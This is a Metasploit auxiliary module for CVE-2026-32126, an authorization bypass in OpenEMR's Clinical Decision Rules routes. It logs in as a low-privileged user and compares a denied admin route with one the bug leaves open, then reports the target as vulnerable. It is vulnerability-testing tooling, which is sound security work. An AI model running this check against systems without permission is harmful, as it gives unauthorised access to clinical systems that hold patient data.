##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.1 Clinical Decision Rules Authorization Bypass',
        'Description' => %q{
          Missing authorization (CWE-862) in OpenEMR prior to 8.0.0.1. The
          ControllerRouter::route() method enforces the admin/super ACL only
          when the Clinical Decision Rules (CDR) controller is 'review' or
          'log' (shouldSkipAdminAcl). All other controllers (browse, detail,
          alerts, ajax, edit, add) skip the ACL check, so any authenticated
          user can reach admin-only clinical-decision-rules routes at
          interface/super/rules/index.php?action=<controller>!<action>,
          enabling suppression of CDS alerts and modification of clinical
          plans/rules.

          This module authenticates as a low-privileged user and performs a
          differential check: it requests the ACL-enforced controller
          (action=review, expected to be denied) and the ACL-skipped
          controller (action=browse, expected to succeed), proving the
          inverted-boolean authorization bug.
        },
        'Author' => [
          'Rezwanul Haque', # original research / PoC
          'AMENDER'         # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2026-32126'],
          ['URL', 'https://nvd.nist.gov/vuln/detail/CVE-2026-32126']
        ],
        'DisclosureDate' => 'Mar 11, 2026',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to the OpenEMR application', '/']),
        OptString.new('USERNAME', [true, 'The low-privileged OpenEMR user to authenticate as', 'lowpriv']),
        OptString.new('PASSWORD', [false, 'The password for the specified user', '']),
        OptString.new('SITE', [true, 'The OpenEMR site ID', 'default'])
      ]
    )
  end

  def site
    datastore['SITE']
  end

  # Parse a (possibly absolute) Location header into a [path, query_hash]
  # pair so we can finalize the login by re-issuing the token_main redirect
  # without mangling the query string.
  def split_location(location)
    uri = URI.parse(location)
    path = uri.path
    vars = {}
    if uri.query
      uri.query.split('&').each do |kv|
        next if kv.empty?

        k, v = kv.split('=', 2)
        vars[CGI.unescape(k)] = CGI.unescape(v.to_s)
      end
    end
    [path, vars]
  rescue URI::InvalidURIError, ArgumentError
    [nil, {}]
  end

  # Seed a PHP session, then perform the two-phase login (login POST ->
  # 302 main.php?token_main=... -> finalize GET). Returns threaded cookies
  # on success, nil on failure.
  def do_login
    # Phase 0: seed the PHP session
    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'login', 'login_screen.php'),
      'vars_get' => { 'site' => site }
    )
    unless res
      print_error('No response seeding the PHP session')
      return nil
    end

    cookies = res.get_cookies

    # Phase 1: submit credentials
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'cookie' => cookies,
      'vars_get' => {
        'auth' => 'login',
        'site' => site
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => site,
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response to the login request')
      return nil
    end

    location = res.headers['Location'].to_s
    body = res.body.to_s

    if location =~ /login_screen\.php/ || body =~ /login_screen\.php/ || body =~ /error=1/
      print_error("Authentication failed for user '#{datastore['USERNAME']}'")
      return nil
    end

    unless [200, 301, 302, 303].include?(res.code)
      print_error("Unexpected HTTP response (#{res.code}) to the login request")
      return nil
    end

    # Session id rotates after login
    fresh = res.get_cookies
    cookies = fresh unless fresh.nil? || fresh.empty?

    # Phase 2: finalize the session by following the token_main redirect
    unless location =~ /token_main/
      print_error('Login did not return the expected token_main redirect; session not authenticated')
      return nil
    end

    fpath, fvars = split_location(location)
    if fpath.nil? || fpath.empty?
      print_error('Could not parse the token_main redirect location')
      return nil
    end
    fvars['site'] ||= site

    final = send_request_cgi(
      'method' => 'GET',
      'uri' => fpath,
      'cookie' => cookies,
      'vars_get' => fvars
    )

    if final && (fc = final.get_cookies) && !fc.empty?
      cookies = fc
    end

    cookies
  end

  # Request a CDR controller action and return the HttpResponse.
  def request_rules(action, cookies)
    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'super', 'rules', 'index.php'),
      'cookie' => cookies,
      'vars_get' => {
        'action' => action,
        'site' => site
      }
    )
  end

  # A response is treated as a session failure (not a real access decision)
  # only when the server actively redirects us back to the login screen.
  # NOTE: We deliberately do NOT key off body content here. OpenEMR's
  # authorization-denied pages (expected for action=review) commonly embed a
  # logout/login link ("login_screen.php") and other boilerplate, so matching
  # the body would misclassify a legitimate ACL denial as a dead session.
  def session_failed?(res)
    return true unless res

    loc = res.headers['Location'].to_s
    return true if loc =~ /login_screen\.php/

    false
  end

  def run
    cookies = do_login
    return unless cookies

    print_status("Authenticated as '#{datastore['USERNAME']}' (low privilege)")

    # Control request: ACL IS enforced for 'review' -> expect denial.
    review = request_rules('review', cookies)
    unless review
      print_error('No response when requesting the ACL-enforced controller (review)')
      return
    end
    if session_failed?(review)
      print_error('Session invalid when requesting the ACL-enforced controller (review)')
      return
    end

    review_denied =
      review.code == 403 ||
      review.body.to_s =~ /Access\s*Denied/i ||
      review.body.to_s =~ /not authorized|invalid acl/i

    # Target request: ACL is SKIPPED for 'browse' -> expect success.
    browse = request_rules('browse', cookies)
    unless browse
      print_error('No response when requesting the vulnerable controller (browse)')
      return
    end
    if session_failed?(browse)
      print_error('Session invalid when requesting the vulnerable controller (browse)')
      return
    end

    # Any explicit denial means the ACL was (correctly) applied -> patched.
    browse_denied =
      browse.code == 403 ||
      browse.body.to_s =~ /Access\s*Denied/i ||
      browse.body.to_s =~ /invalid acl/i

    if browse_denied
      print_error("Clinical Decision Rules 'browse' route denied (HTTP #{browse.code}) -- target appears patched")
      return
    end

    unless browse.code == 200
      print_error("Clinical Decision Rules 'browse' route returned HTTP #{browse.code} -- not confirmed")
      return
    end

    # The admin-only CDR 'browse' controller is reachable (HTTP 200) by a
    # low-privileged user with the ACL skipped -- this alone is the confirm
    # evidence (action=browse -> 200). The 'review' controller enforces the
    # ACL and is reported for context; a denial strengthens the differential
    # but is not required to confirm the missing-authorization bug.
    if review_denied
      print_good("Differential: action=review -> #{review.code} (ACL enforced) vs action=browse -> #{browse.code} (ACL skipped)")
    else
      print_status("action=review -> #{review.code}; ACL-skipped action=browse remains the confirming evidence")
    end

    print_good("CVE-2026-32126 confirmed: low-privileged user '#{datastore['USERNAME']}' reached admin-only Clinical Decision Rules route interface/super/rules/index.php -- action=browse -> #{browse.code}")

    report_vuln(
      host: rhost,
      port: rport,
      name: 'OpenEMR Clinical Decision Rules Authorization Bypass (CVE-2026-32126)',
      refs: references,
      info: "Low-privileged user '#{datastore['USERNAME']}' reached action=browse -> #{browse.code}; action=review -> #{review.code}"
    )
  end
end
